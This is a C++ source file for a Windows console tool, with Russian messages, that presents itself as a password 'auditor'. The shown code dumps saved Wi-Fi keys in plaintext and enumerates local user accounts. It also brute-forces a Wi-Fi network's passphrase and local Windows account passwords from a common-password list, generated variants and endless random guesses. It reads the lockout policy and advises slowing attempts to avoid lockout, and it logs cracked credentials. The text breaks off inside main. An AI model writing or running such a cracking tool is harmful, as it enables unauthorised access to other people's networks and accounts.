#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <wlanapi.h>
#include <lm.h>
#include <cstdio>
#include <cstdint>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <iostream>
#include <string>
#include <vector>
#include <fstream>
#include <chrono>
#include <atomic>
#include <thread>
#include <sstream>
#include <iomanip>
#include <mutex>
#include <set>
#include <algorithm>
#include <random>
#include <unordered_set>

#pragma comment(lib, "wlanapi.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "netapi32.lib")

// ---------------- terminal ----------------
static void enableVT() {
    HANDLE h = GetStdHandle(STD_OUTPUT_HANDLE);
    DWORD m = 0; GetConsoleMode(h, &m);
    SetConsoleMode(h, m | ENABLE_VIRTUAL_TERMINAL_PROCESSING);
    SetConsoleOutputCP(CP_UTF8);
}

static const char* CLR_RST = "\x1b[0m";
static const char* CLR_DIM = "\x1b[2m";
static const char* CLR_RED = "\x1b[31m";
static const char* CLR_GRN = "\x1b[32m";
static const char* CLR_YEL = "\x1b[33m";
static const char* CLR_CYN = "\x1b[36m";
static const char* CLR_BLD = "\x1b[1m";

// ---------------- logging ----------------
static std::string g_logPath;
static std::mutex g_logMtx;

static void logLine(const std::string& line) {
    if (g_logPath.empty()) return;
    std::lock_guard<std::mutex> lk(g_logMtx);
    std::ofstream f(g_logPath, std::ios::app);
    if (f) f << line << "\n";
}

static void setLogPath() {
    time_t t = time(nullptr);
    struct tm lt; localtime_s(&lt, &t);
    char buf[64];
    strftime(buf, sizeof(buf), "sigma_pocana_67_%Y%m%d_%H%M%S.log", &lt);
    g_logPath = buf;
}

// ---------------- misc ----------------
static std::atomic<bool> g_stop{ false };
static std::atomic<uint64_t> g_tried{ 0 };

static BOOL WINAPI ctrlHandler(DWORD) { g_stop = true; return TRUE; }

static std::wstring widen(const std::string& s) {
    if (s.empty()) return {};
    int n = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, nullptr, 0);
    std::wstring w(n ? n - 1 : 0, 0);
    if (n > 1) MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, w.data(), n);
    return w;
}

static std::string narrow(const std::wstring& w) {
    if (w.empty()) return {};
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), -1, nullptr, 0, nullptr, nullptr);
    std::string s(n ? n - 1 : 0, 0);
    if (n > 1) WideCharToMultiByte(CP_UTF8, 0, w.c_str(), -1, s.data(), n, nullptr, nullptr);
    return s;
}

static bool isAdmin() {
    BOOL adm = FALSE;
    PSID g = nullptr;
    SID_IDENTIFIER_AUTHORITY a = SECURITY_NT_AUTHORITY;
    if (AllocateAndInitializeSid(&a, 2, SECURITY_BUILTIN_DOMAIN_RID,
        DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &g)) {
        CheckTokenMembership(nullptr, g, &adm);
        FreeSid(g);
    }
    return adm != FALSE;
}

static std::wstring xmlEscape(const std::wstring& s) {
    std::wstring o; o.reserve(s.size() + 8);
    for (wchar_t c : s) {
        switch (c) {
        case L'&':  o += L"&amp;";  break;
        case L'<':  o += L"&lt;";   break;
        case L'>':  o += L"&gt;";   break;
        case L'"':  o += L"&quot;"; break;
        case L'\'': o += L"&apos;"; break;
        default:    o += c;
        }
    }
    return o;
}

// ---------------- wordlist / generator ----------------
static const char* BASE_WORDS[] = {
    "password","123456","12345678","qwerty","123456789","12345","1234",
    "111111","1234567","dragon","123123","baseball","abc123","football",
    "monkey","letmein","696969","shadow","master","666666","qwertyuiop",
    "123321","mustang","1234567890","michael","654321","superman","1qaz2wsx",
    "7777777","121212","000000","qazwsx","123qwe","killer","trustno1",
    "jordan","jennifer","zxcvbnm","asdfgh","hunter","buster","soccer","harley",
    "batman","andrew","tigger","sunshine","iloveyou","2000","charlie","robert",
    "thomas","hockey","ranger","daniel","starwars","klaster","112233","george",
    "computer","michelle","jessica","pepper","1111","zxcvbn","555555","11111111",
    "131313","freedom","777777","pass","maggie","159753","aaaaaa","ginger",
    "princess","joshua","cheese","amanda","summer","love","ashley","nicole",
    "chelsea","biteme","matthew","access","yankees","987654321","dallas",
    "austin","thunder","taylor","matrix","montana","moon","moscow",
    "administrator","admin","root","toor","changeme","P@ssw0rd","Password1",
    "Qwerty123","1234qwer","q1w2e3r4","welcome","welcome1","welcome123",
    "passw0rd","p@ssword","admin123","root123","test","test123","user",
    "guest","default","system","manager","secret","server","client","home",
    "house","school","work","office","windows","linux","cisco","netgear",
    "dlink","tplink","linksys","asus","zyxel","mikrotik","ubiquiti",
    "wifi","internet","network","router","modem","access","connect",
    "wireless","homewifi","mywifi","belkin","smc","trendnet","actiontec",
    "motorola","arris","technicolor","sagem","huawei","zte","xiaomi",
    "samsung","apple","iphone","android","google","facebook","twitter",
    "youtube","instagram","snapchat","tiktok","telegram","whatsapp",
    "qwerty123","qwerty1","qwerty12","qwerty1234","asdf1234","zxcv1234",
    "password123","password1","password12","password1234","passw0rd",
    "p@ssw0rd","p@ssword","adminadmin","administrator1","rootroot"
};

static std::vector<std::string> readWordlist(const std::string& path) {
    std::vector<std::string> out;
    std::ifstream f(path, std::ios::binary);
    if (!f) {
        std::fprintf(stderr, "%s[-] не могу открыть словарь: %s%s\n", CLR_RED, path.c_str(), CLR_RST);
        return out;
    }
    std::string line;
    while (std::getline(f, line)) {
        if (!line.empty() && line.back() == '\r') line.pop_back();
        if (!line.empty()) out.push_back(line);
    }
    return out;
}

static std::string leet(const std::string& s) {
    std::string r = s;
    for (char& c : r) {
        switch (c) {
        case 'a': case 'A': c = '@'; break;
        case 'o': case 'O': c = '0'; break;
        case 'e': case 'E': c = '3'; break;
        case 'i': case 'I': c = '1'; break;
        case 's': case 'S': c = '$'; break;
        case 'l': case 'L': c = '1'; break;
        case 't': case 'T': c = '7'; break;
        }
    }
    return r;
}

static std::string capitalize(const std::string& s) {
    if (s.empty()) return s;
    std::string r = s;
    r[0] = (char)toupper((unsigned char)r[0]);
    return r;
}

static std::string upper(const std::string& s) {
    std::string r = s;
    for (char& c : r) c = (char)toupper((unsigned char)c);
    return r;
}

static std::string randomPassword(std::mt19937_64& rng) {
    static const char charset[] =
        "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()-_=+[]{};:,.?";
    std::uniform_int_distribution<size_t> lengthDist(8, 16);
    std::uniform_int_distribution<size_t> charDist(0, sizeof(charset) - 2);
    std::string out(lengthDist(rng), '\0');
    for (char& c : out) c = charset[charDist(rng)];
    return out;
}

static std::vector<std::string> generateDynamicList(const std::string& customBase = "") {
    std::vector<std::string> bases;
    for (auto w : BASE_WORDS) bases.emplace_back(w);

    if (!customBase.empty()) {
        bases.push_back(customBase);
        bases.push_back(capitalize(customBase));
        bases.push_back(upper(customBase));
        bases.push_back(leet(customBase));
    }

    const char* suffixes[] = { "", "1", "12", "123", "1234", "12345", "123456",
                               "!", "@", "#", "$", "!!", "!@#", "2023", "2024",
                               "2025", "2026", "2020", "2021", "2022", "69", "67",
                               "777", "666", "007", "01", "11", "22", "88", "99" };
    const char* prefixes[] = { "", "1", "123", "!", "my", "the", "mr", "super" };

    std::set<std::string> unique;
    for (const auto& b : bases) {
        std::vector<std::string> variants = { b, capitalize(b), upper(b), leet(b) };
        for (const auto& v : variants) {
            for (auto p : prefixes) {
                for (auto s : suffixes) {
                    std::string cand = std::string(p) + v + s;
                    if (cand.size() >= 8 && cand.size() <= 63) {
                        unique.insert(cand);
                    }
                }
            }
        }
    }

    std::vector<std::string> out(unique.begin(), unique.end());
    std::printf("  %s[i]%s сгенерировано уникальных паролей: %s%zu%s\n",
        CLR_DIM, CLR_RST, CLR_CYN, out.size(), CLR_RST);
    return out;
}

// ---------------- banner / menu ----------------
static void banner() {
    std::printf("%s%s", CLR_CYN, CLR_BLD);
    std::printf(
        "\n"
        "  ╔══════════════════════════════════════════════════════════╗\n"
        "  ║   сигма слово поцана 67 коц бротаныч                     ║\n"
        "  ║   WiFi + Windows account password auditor                ║\n"
        "  ╚══════════════════════════════════════════════════════════╝\n"
        "%s\n", CLR_RST);
}

static void statusLine(const char* label, const std::string& value, const char* color) {
    std::printf("  %s[i]%s %-14s %s%s%s\n", CLR_DIM, CLR_RST, label, color, value.c_str(), CLR_RST);
}

static void envReport() {
    statusLine("админ", isAdmin() ? "ДА" : "нет", isAdmin() ? CLR_GRN : CLR_YEL);
    statusLine("лог", g_logPath, CLR_DIM);
    std::printf("\n");
}

static void usage() {
    std::printf(
        "  %susage%s\n"
        "    sigma_pocana_67.exe                            # интерактивное меню\n"
        "    sigma_pocana_67.exe wifi-list                  # список сетей\n"
        "    sigma_pocana_67.exe wifi-saved                 # сохранённые пароли\n"
        "    sigma_pocana_67.exe wifi-brute --ssid X [--wordlist F | --gen [BASE]] [--delay-ms N]\n"
        "    sigma_pocana_67.exe users                      # локальные юзеры\n"
        "    sigma_pocana_67.exe account-brute --user U [--wordlist F | --gen [BASE]] [--delay-ms N]\n"
        "\n"
        "    --gen [BASE]         сгенерировать список (если BASE не указан — только встроенные)\n"
        "    --wordlist FILE      использовать свой словарь\n"
        "    --dry-run            только проверить словарь, без попыток\n"
        "    --log FILE           путь к логу (по умолчанию авто)\n"
        "\n"
        "  общие флаги: --no-banner\n",
        CLR_DIM, CLR_RST);
}

static std::string ask(const char* prompt) {
    std::printf("  %s?%s %s ", CLR_CYN, CLR_RST, prompt);
    std::fflush(stdout);
    std::string s;
    std::getline(std::cin, s);
    return s;
}

// ---------------- WiFi ----------------
struct WlanCtx {
    HANDLE       handle = nullptr;
    GUID         iface{};
    std::wstring desc;
};

static bool wlanOpen(WlanCtx& c) {
    DWORD ver = 0;
    if (WlanOpenHandle(2, nullptr, &ver, &c.handle) != ERROR_SUCCESS) return false;
    PWLAN_INTERFACE_INFO_LIST list = nullptr;
    if (WlanEnumInterfaces(c.handle, nullptr, &list) != ERROR_SUCCESS) {
        WlanCloseHandle(c.handle, nullptr); return false;
    }
    bool ok = false;
    if (list->dwNumberOfItems > 0) {
        c.iface = list->InterfaceInfo[0].InterfaceGuid;
        c.desc = list->InterfaceInfo[0].strInterfaceDescription;
        ok = true;
    }
    WlanFreeMemory(list);
    if (!ok) WlanCloseHandle(c.handle, nullptr);
    return ok;
}

static void wlanClose(WlanCtx& c) {
    if (c.handle) WlanCloseHandle(c.handle, nullptr);
    c.handle = nullptr;
}

static std::wstring extractTag(const std::wstring& xml, const wchar_t* tag) {
    std::wstring open = std::wstring(L"<") + tag + L">";
    std::wstring close = std::wstring(L"</") + tag + L">";
    size_t a = xml.find(open);
    if (a == std::wstring::npos) return L"";
    a += open.size();
    size_t b = xml.find(close, a);
    if (b == std::wstring::npos) return L"";
    return xml.substr(a, b - a);
}

static std::wstring extractSsid(const std::wstring& xml) {
    size_t s = xml.find(L"<SSID>");
    if (s == std::wstring::npos) return L"";
    size_t n = xml.find(L"<name>", s);
    if (n == std::wstring::npos) return L"";
    n += 6;
    size_t e = xml.find(L"</name>", n);
    if (e == std::wstring::npos) return L"";
    return xml.substr(n, e - n);
}

static const char* authName(DOT11_AUTH_ALGORITHM a) {
    switch (a) {
    case DOT11_AUTH_ALGO_80211_OPEN:        return "open";
    case DOT11_AUTH_ALGO_80211_SHARED_KEY:  return "wep";
    case DOT11_AUTH_ALGO_WPA:               return "wpa-e";
    case DOT11_AUTH_ALGO_WPA_PSK:           return "wpa-psk";
    case DOT11_AUTH_ALGO_RSNA:              return "wpa2-e";
    case DOT11_AUTH_ALGO_RSNA_PSK:          return "wpa2";
    case DOT11_AUTH_ALGO_WPA3:              return "wpa3-e";
    case DOT11_AUTH_ALGO_WPA3_SAE:          return "wpa3-sae";
    default: return "?";
    }
}

static void wifiList(WlanCtx& c) {
    PWLAN_AVAILABLE_NETWORK_LIST nets = nullptr;
    if (WlanGetAvailableNetworkList(c.handle, &c.iface, 0, nullptr, &nets) != ERROR_SUCCESS) {
        std::printf("  %s[-] нет доступных сетей%s\n", CLR_RED, CLR_RST);
        return;
    }
    std::printf("  %s%s:%s %s\n\n", CLR_DIM, "адаптер", CLR_RST, narrow(c.desc).c_str());
    for (DWORD i = 0; i < nets->dwNumberOfItems; i++) {
        auto& n = nets->Network[i];
        std::string ssid(reinterpret_cast<const char*>(n.dot11Ssid.ucSSID), n.dot11Ssid.uSSIDLength);
        std::printf("  %-32s  %-8s  signal=%lu%%\n",
            ssid.empty() ? "<hidden>" : ssid.c_str(),
            authName(n.dot11DefaultAuthAlgorithm), n.wlanSignalQuality);
    }
    WlanFreeMemory(nets);
}

static void wifiSaved(WlanCtx& c) {
    if (!isAdmin()) {
        std::printf("  %s[-] нужны права администратора для чтения сохранённых ключей%s\n",
            CLR_RED, CLR_RST);
        return;
    }
    PWLAN_PROFILE_INFO_LIST profiles = nullptr;
    if (WlanGetProfileList(c.handle, &c.iface, nullptr, &profiles) != ERROR_SUCCESS) {
        std::printf("  %s[-] не могу получить список профилей%s\n", CLR_RED, CLR_RST);
        return;
    }
    std::printf("  %s%s:%s %s\n\n", CLR_DIM, "адаптер", CLR_RST, narrow(c.desc).c_str());
    for (DWORD i = 0; i < profiles->dwNumberOfItems; i++) {
        const wchar_t* name = profiles->ProfileInfo[i].strProfileName;
        LPWSTR xml = nullptr;
        DWORD flags = WLAN_PROFILE_GET_PLAINTEXT_KEY;
        DWORD r = WlanGetProfile(c.handle, &c.iface, name, nullptr, &xml, &flags, nullptr);
        if (r != ERROR_SUCCESS || !xml) continue;
        std::wstring wx(xml);
        WlanFreeMemory(xml);
        std::wstring key = extractTag(wx, L"keyMaterial");
        std::wstring ssid = extractSsid(wx);
        std::wstring shown = ssid.empty() ? std::wstring(name) : ssid;
        std::string shownU = narrow(shown);
        std::string keyU = key.empty() ? std::string("<none>") : narrow(key);
        std::string nameU = narrow(name);
        std::printf("  %s●%s %-32s -> %s%-32s%s  %s[%s]%s\n",
            CLR_GRN, CLR_RST,
            shownU.c_str(),
            CLR_YEL,
            keyU.c_str(),
            CLR_RST, CLR_DIM, nameU.c_str(), CLR_RST);
        logLine("WIFI_SAVED\t" + narrow(ssid) + "\t" + narrow(key));
    }
    WlanFreeMemory(profiles);
}

static std::wstring buildProfile(const std::wstring& profileName, const std::wstring& ssid,
    const std::wstring& pass,
    const wchar_t* auth, const wchar_t* enc) {
    std::wstring x;
    x += L"<?xml version=\"1.0\"?>\n";
    x += L"<WLANProfile xmlns=\"http://www.microsoft.com/networking/WLAN/profile/v1\">\n";
    x += L"  <name>" + xmlEscape(profileName) + L"</name>\n";
    x += L"  <SSIDConfig><SSID><name>" + xmlEscape(ssid) + L"</name></SSID></SSIDConfig>\n";
    x += L"  <connectionType>ESS</connectionType>\n";
    x += L"  <connectionMode>manual</connectionMode>\n";
    x += L"  <MSM><security>\n";
    x += L"    <authEncryption>\n";
    x += std::wstring(L"      <authentication>") + auth + L"</authentication>\n";
    x += std::wstring(L"      <encryption>") + enc + L"</encryption>\n";
    x += L"      <useOneX>false</useOneX>\n";
    x += L"    </authEncryption>\n";
    x += L"    <sharedKey>\n";
    x += L"      <keyType>passPhrase</keyType>\n";
    x += L"      <protected>false</protected>\n";
    x += L"      <keyMaterial>" + xmlEscape(pass) + L"</keyMaterial>\n";
    x += L"    </sharedKey>\n";
    x += L"  </security></MSM>\n";
    x += L"</WLANProfile>\n";
    return x;
}

static bool lookupAuth(const std::string& ssid, DOT11_AUTH_ALGORITHM& out) {
    WlanCtx tmp;
    if (!wlanOpen(tmp)) return false;
    PWLAN_AVAILABLE_NETWORK_LIST nets = nullptr;
    bool found = false;
    if (WlanGetAvailableNetworkList(tmp.handle, &tmp.iface, 0, nullptr, &nets) == ERROR_SUCCESS) {
        for (DWORD i = 0; i < nets->dwNumberOfItems; i++) {
            auto& n = nets->Network[i];
            if (n.dot11Ssid.uSSIDLength == ssid.size() &&
                std::memcmp(n.dot11Ssid.ucSSID, ssid.data(), ssid.size()) == 0) {
                out = n.dot11DefaultAuthAlgorithm;
                found = true;
                break;
            }
        }
        WlanFreeMemory(nets);
    }
    wlanClose(tmp);
    return found;
}

static bool tryWifiPassword(WlanCtx& c, const std::string& ssidUtf8,
    const std::wstring& pass,
    const wchar_t* auth, const wchar_t* enc,
    int timeoutMs) {
    if (pass.size() < 8 || pass.size() > 63) return false;

    static std::atomic<uint64_t> cnt{ 0 };
    wchar_t tmpName[64];
    swprintf_s(tmpName, 64, L"sigma_try_%llu", (unsigned long long)cnt++);

    std::wstring ssidW = widen(ssidUtf8);
    std::wstring xml = buildProfile(tmpName, ssidW, pass, auth, enc);

    DWORD reason = 0;
    DWORD r = WlanSetProfile(c.handle, &c.iface, 0, xml.c_str(), nullptr, TRUE, nullptr, &reason);
    if (r != ERROR_SUCCESS) return false;

    WLAN_CONNECTION_PARAMETERS params{};
    params.wlanConnectionMode = wlan_connection_mode_temporary_profile;
    params.strProfile = tmpName;
    params.dot11BssType = dot11_BSS_type_infrastructure;
    params.dwFlags = 0;

    if (WlanConnect(c.handle, &c.iface, &params, nullptr) != ERROR_SUCCESS) {
        WlanDeleteProfile(c.handle, &c.iface, tmpName, nullptr);
        return false;
    }

    bool ok = false;
    auto deadline = std::chrono::steady_clock::now() + std::chrono::milliseconds(timeoutMs);
    while (!g_stop && std::chrono::steady_clock::now() < deadline) {
        std::this_thread::sleep_for(std::chrono::milliseconds(300));
        DWORD sz = 0;
        PWLAN_CONNECTION_ATTRIBUTES attr = nullptr;
        if (WlanQueryInterface(c.handle, &c.iface, wlan_intf_opcode_current_connection,
            nullptr, &sz, reinterpret_cast<PVOID*>(&attr), nullptr) == ERROR_SUCCESS
            && attr) {
            if (attr->isState == wlan_interface_state_connected) {
                auto& s = attr->wlanAssociationAttributes.dot11Ssid;
                if (s.uSSIDLength == ssidUtf8.size() &&
                    std::memcmp(s.ucSSID, ssidUtf8.data(), s.uSSIDLength) == 0) ok = true;
            }
            WlanFreeMemory(attr);
        }
        if (ok) break;
    }

    WlanDisconnect(c.handle, &c.iface, nullptr);
    std::this_thread::sleep_for(std::chrono::milliseconds(120));
    WlanDeleteProfile(c.handle, &c.iface, tmpName, nullptr);
    std::this_thread::sleep_for(std::chrono::milliseconds(120));
    return ok;
}

static void renderProgress(uint64_t tried, double rate, const std::string& cur) {
    std::printf("\r  %s[~~~]%s %llu попыток  %s%.1f/s%s  %s%-24s%s",
        CLR_CYN, CLR_RST, (unsigned long long)tried,
        CLR_DIM, rate, CLR_RST,
        CLR_YEL, cur.substr(0, 24).c_str(), CLR_RST);
    std::fflush(stdout);
}

static int wifiBrute(WlanCtx& c, const std::string& ssid,
    std::vector<std::string> words, int delayMs) {
    if (words.empty()) { std::printf("  %s[-] пустой словарь%s\n", CLR_RED, CLR_RST); return 1; }
    if (ssid.empty()) { std::printf("  %s[-] не задан --ssid%s\n", CLR_RED, CLR_RST); return 1; }

    DOT11_AUTH_ALGORITHM algo = DOT11_AUTH_ALGO_RSNA_PSK;
    lookupAuth(ssid, algo);
    const wchar_t* auth = L"WPA2PSK";
    const wchar_t* enc = L"AES";
    switch (algo) {
    case DOT11_AUTH_ALGO_WPA_PSK:  auth = L"WPAPSK";     break;
    case DOT11_AUTH_ALGO_WPA3_SAE: auth = L"WPA3SAE";    break;
    case DOT11_AUTH_ALGO_80211_OPEN:
        std::printf("  %s[-] сеть открытая, пароль не нужен%s\n", CLR_YEL, CLR_RST);
        return 1;
    default: break;
    }

    std::printf("  %s[i]%s ssid      %s%s%s\n", CLR_DIM, CLR_RST, CLR_CYN, ssid.c_str(), CLR_RST);
    std::printf("  %s[i]%s auth      %s\n", CLR_DIM, CLR_RST, authName(algo));
    std::printf("  %s[i]%s кандидатов %zu\n\n", CLR_DIM, CLR_RST, words.size());

    std::random_device rd;
    std::mt19937_64 rng(rd());
    std::shuffle(words.begin(), words.end(), rng);
    std::unordered_set<std::string> attempted;
    attempted.reserve(words.size());
    std::printf("  %s[i]%s список перемешан; после него начнётся случайный подбор%s\n\n",
        CLR_DIM, CLR_RST, CLR_RST);

    auto t0 = std::chrono::steady_clock::now();
    auto attempt = [&](const std::string& candidate) -> bool {
        g_tried++;
        auto now = std::chrono::steady_clock::now();
        double elapsed = std::chrono::duration<double>(now - t0).count();
        double rate = elapsed > 0.0 ? g_tried.load() / elapsed : 0.0;
        renderProgress(g_tried.load(), rate, candidate);

        if (tryWifiPassword(c, ssid, widen(candidate), auth, enc, 6000)) {
            double dt = std::chrono::duration<double>(
                std::chrono::steady_clock::now() - t0).count();
            std::printf("\r%s[+] ПОДОШЁЛ: %s%s  (%.1fs, %llu попыток)%s\n",
                CLR_GRN, candidate.c_str(), CLR_DIM, dt,
                (unsigned long long)g_tried.load(), CLR_RST);
            logLine("WIFI_MATCH\t" + ssid + "\t" + candidate);
            return true;
        }
        if (delayMs > 0) std::this_thread::sleep_for(std::chrono::milliseconds(delayMs));
        return false;
    };

    for (const auto& word : words) {
        if (g_stop) break;
        if (!attempted.insert(word).second) continue;
        if (attempt(word)) return 0;
    }

    if (!g_stop) {
        std::printf("\n  %s[i]%s словарь исчерпан; генерирую новые случайные пароли...%s\n",
            CLR_DIM, CLR_RST, CLR_RST);
    }
    while (!g_stop) {
        std::string candidate;
        do { candidate = randomPassword(rng); } while (!attempted.insert(candidate).second);
        if (attempt(candidate)) return 0;
    }

    std::printf("\r%s[-] не найден за %llu попыток%s%s\n",
        CLR_RED, (unsigned long long)g_tried.load(), CLR_DIM,
        (g_stop ? " (прервано)" : ""), CLR_RST);
    return 2;
}

// ---------------- Windows accounts ----------------
static std::vector<std::wstring> localUsers() {
    std::vector<std::wstring> out;
    LPUSER_INFO_0 buf = nullptr;
    DWORD read = 0, total = 0, resume = 0;
    do {
        DWORD r = NetUserEnum(nullptr, 0, FILTER_NORMAL_ACCOUNT,
            reinterpret_cast<LPBYTE*>(&buf),
            MAX_PREFERRED_LENGTH, &read, &total, &resume);
        if (r != NERR_Success && r != ERROR_MORE_DATA) break;
        for (DWORD i = 0; i < read; i++) out.emplace_back(buf[i].usri0_name);
        NetApiBufferFree(buf); buf = nullptr;
    } while (resume != 0);
    return out;
}

struct LockoutPolicy { DWORD threshold, durationSec, windowSec; };

static bool getLockoutPolicy(LockoutPolicy& p) {
    USER_MODALS_INFO_3* m = nullptr;
    if (NetUserModalsGet(nullptr, 3, reinterpret_cast<LPBYTE*>(&m)) != NERR_Success || !m) return false;
    p.threshold = m->usrmod3_lockout_threshold;
    p.durationSec = m->usrmod3_lockout_duration;
    p.windowSec = m->usrmod3_lockout_observation_window;
    NetApiBufferFree(m);
    return true;
}

static bool tryAccountPassword(const std::wstring& user, const std::wstring& pass) {
    HANDLE tok = nullptr;
    BOOL ok = LogonUserW(user.c_str(), L".", pass.c_str(),
        LOGON32_LOGON_INTERACTIVE, LOGON32_PROVIDER_DEFAULT, &tok);
    if (tok) CloseHandle(tok);
    return ok != FALSE;
}

static int accountBrute(const std::string& userUtf8,
    std::vector<std::string> words, int delayMs) {
    if (words.empty()) { std::printf("  %s[-] пустой словарь%s\n", CLR_RED, CLR_RST); return 1; }
    std::wstring user = widen(userUtf8);

    LockoutPolicy lp{};
    if (getLockoutPolicy(lp)) {
        if (lp.threshold == 0) {
            std::printf("  %s[i]%s lockout    %sвыключен%s\n", CLR_DIM, CLR_RST, CLR_GRN, CLR_RST);
        }
        else {
            std::printf("  %s[!]%s lockout    %s%lu попыток / %lus окно / %lus блок%s\n",
                CLR_YEL, CLR_RST, CLR_YEL,
                lp.threshold, lp.windowSec, lp.durationSec, CLR_RST);
            std::printf("  %s[!] бесконечный случайный подбор быстро исчерпает порог блокировки%s\n",
                CLR_YEL, CLR_RST);
            std::printf("  %s[!] используй --delay-ms, чтобы растянуть попытки во времени%s\n",
                CLR_YEL, CLR_RST);
        }
    }

    std::printf("  %s[i]%s аккаунт   %s%s%s\n", CLR_DIM, CLR_RST, CLR_CYN, narrow(user).c_str(), CLR_RST);
    std::printf("  %s[i]%s кандидатов %zu\n\n", CLR_DIM, CLR_RST, words.size());

    std::random_device rd;
    std::mt19937_64 rng(rd());
    std::shuffle(words.begin(), words.end(), rng);
    std::unordered_set<std::string> attempted;
    attempted.reserve(words.size());
    std::printf("  %s[i]%s список перемешан; после него начнётся случайный подбор%s\n\n",
        CLR_DIM, CLR_RST, CLR_RST);

    auto t0 = std::chrono::steady_clock::now();
    auto attempt = [&](const std::string& candidate) -> bool {
        g_tried++;
        auto now = std::chrono::steady_clock::now();
        double elapsed = std::chrono::duration<double>(now - t0).count();
        double rate = elapsed > 0.0 ? g_tried.load() / elapsed : 0.0;
        renderProgress(g_tried.load(), rate, candidate);

        if (tryAccountPassword(user, widen(candidate))) {
            double dt = std::chrono::duration<double>(
                std::chrono::steady_clock::now() - t0).count();
            std::printf("\r%s[+] ПОДОШЁЛ: %s%s  (%.1fs, %llu попыток)%s\n",
                CLR_GRN, candidate.c_str(), CLR_DIM, dt,
                (unsigned long long)g_tried.load(), CLR_RST);
            logLine("ACCOUNT_MATCH\t" + userUtf8 + "\t" + candidate);
            return true;
        }
        if (delayMs > 0) std::this_thread::sleep_for(std::chrono::milliseconds(delayMs));
        return false;
    };

    for (const auto& word : words) {
        if (g_stop) break;
        if (!attempted.insert(word).second) continue;
        if (attempt(word)) return 0;
    }

    if (!g_stop) {
        std::printf("\n  %s[i]%s словарь исчерпан; генерирую новые случайные пароли...%s\n",
            CLR_DIM, CLR_RST, CLR_RST);
    }
    while (!g_stop) {
        std::string candidate;
        do { candidate = randomPassword(rng); } while (!attempted.insert(candidate).second);
        if (attempt(candidate)) return 0;
    }
    std::printf("\r%s[-] не найден за %llu попыток%s%s\n",
        CLR_RED, (unsigned long long)g_tried.load(), CLR_DIM,
        (g_stop ? " (прервано)" : ""), CLR_RST);
    return 2;
}

// ---------------- CLI ----------------
static std::string argValue(int argc, char** argv, const char* flag) {
    for (int i = 1; i + 1 < argc; i++)
        if (std::strcmp(argv[i], flag) == 0) return argv[i + 1];
    return {};
}

static bool argFlag(int argc, char** argv, const char* flag) {
    for (int i = 1; i < argc; i++)
        if (std::strcmp(argv[i], flag) == 0) return true;
    return false;
}

// Проверяет, есть ли --gen, и если за ним идёт слово (не флаг) — возвращает его.
static bool hasGen(int argc, char** argv, std::string& customBase) {
    for (int i = 1; i < argc; i++) {
        if (std::strcmp(argv[i], "--gen") == 0) {
            if (i + 1 < argc && argv[i + 1][0] != '-') {
                customBase = argv[i + 1];
            }
            return true;
        }
    }
    return false;
}

static int interactive() {
    envReport();
    std::printf("  %sменю%s\n", CLR_BLD, CLR_RST);
    std::printf("    1) WiFi: список сетей\n");
    std::printf("    2) WiFi: сохранённые пароли\n");
    std::printf("    3) WiFi: перебор по словарю/генератору\n");
    std::printf("    4) Windows: список локальных юзеров\n");
    std::printf("    5) Windows: перебор пароля аккаунта\n");
    std::printf("    6) Только сгенерировать и сохранить словарь в файл\n");
    std::printf("    q) выход\n\n");

    std::string c = ask("выбор:");
    if (c == "1") {
        WlanCtx w; if (!wlanOpen(w)) { std::printf("  %s[-] нет WLAN%s\n", CLR_RED, CLR_RST); return 1; }
        wifiList(w); wlanClose(w); return 0;
    }
    if (c == "2") {
        WlanCtx w; if (!wlanOpen(w)) { std::printf("  %s[-] нет WLAN%s\n", CLR_RED, CLR_RST); return 1; }
        wifiSaved(w); wlanClose(w); return 0;
    }
    if (c == "3") {
        WlanCtx w; if (!wlanOpen(w)) { std::printf("  %s[-] нет WLAN%s\n", CLR_RED, CLR_RST); return 1; }
        wifiList(w);
        std::string ssid = ask("ssid:");
        std::string wl = ask("словарь (пусто = встроенный/генератор):");
        std::vector<std::string> words;
        if (wl.empty()) {
            std::string base = ask("базовое слово (Enter = без кастомного):");
            words = generateDynamicList(base);
        }
        else {
            words = readWordlist(wl);
        }
        int rc = wifiBrute(w, ssid, words, 0);
        wlanClose(w); return rc;
    }
    if (c == "4") {
        for (auto& n : localUsers()) std::printf("  ● %s\n", narrow(n).c_str());
        return 0;
    }
    if (c == "5") {
        for (auto& n : localUsers()) std::printf("  ● %s\n", narrow(n).c_str());
        std::string u = ask("аккаунт:");
        std::string wl = ask("словарь (пусто = встроенный/генератор):");
        std::vector<std::string> words;
        if (wl.empty()) {
            std::string base = ask("базовое слово (Enter = без кастомного):");
            words = generateDynamicList(base);
        }
        else {
            words = readWordlist(wl);
        }
        return accountBrute(u, words, 0);
    }
    if (c == "6") {
        std::string base = ask("базовое слово (Enter = без кастомного):");
        auto words = generateDynamicList(base);
        std::string outFile = ask("файл для сохранения (Enter = generated.txt):");
        if (outFile.empty()) outFile = "generated.txt";
        std::ofstream f(outFile);
        for (auto& w : words) f << w << "\n";
        std::printf("  %s[+]%s сохранено %zu паролей в %s\n", CLR_GRN, CLR_RST, words.size(), outFile.c_str());
        return 0;
    }
    return 0;
}

int main(int argc, char** argv) {
    SetConsoleCtrlHandler(ctrlHandler, TRUE);
    enableVT();
    setLogPath();

    bool noBanner = argFlag(argc, argv, "--no-banner");
    if (!noBanner) banner();

    if (argc < 2) return interactive();

    std::string cmd = argv[1];
    bool dry = argFlag(argc, argv, "--dry-run");
    std::string logOverride = argValue(argc, argv, "--log");
    if (!logOverride.empty()) g_logPath = logOverride;
    int delayMs = std::atoi(argValue(argc, argv, "--delay-ms").c_str());

    std::string customBase;
    bool useGen = hasGen(argc, argv, customBase);

    auto getWords = [&](const std::string& wlArg) -> std::vector<std::string> {
        if (useGen) return generateDynamicList(customBase);
        if (!wlArg.empty()) return readWordlist(wlArg);
        return {}; // signal empty
        };

    if (cmd == "wifi-list" || cmd == "wifi-saved" || cmd == "wifi-brute") {
        WlanCtx c;
        if (!wlanOpen(c)) {
            std::printf("  %s[-] WLAN-адаптер не найден%s\n", CLR_RED, CLR_RST);
            return 1;
        }
        int rc = 0;
